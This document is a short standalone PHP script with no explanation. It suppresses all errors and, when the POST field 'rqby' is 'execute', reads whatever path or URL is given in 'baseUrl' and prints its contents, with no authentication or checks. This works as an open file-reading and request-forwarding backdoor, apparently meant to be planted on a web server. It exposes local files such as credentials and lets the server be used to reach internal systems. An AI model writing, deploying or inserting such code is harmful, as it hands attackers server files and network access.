<?php
    error_reporting(0);
    $mod = @$_POST['rqby'];
    if($mod=='execute'){
        $baseurl = $_POST['baseUrl'];
        if($baseurl!=''){echo file_get_contents($baseurl);}
        else{echo 'Invalid request';}
    }
    else{echo 'Invalid request';}
?>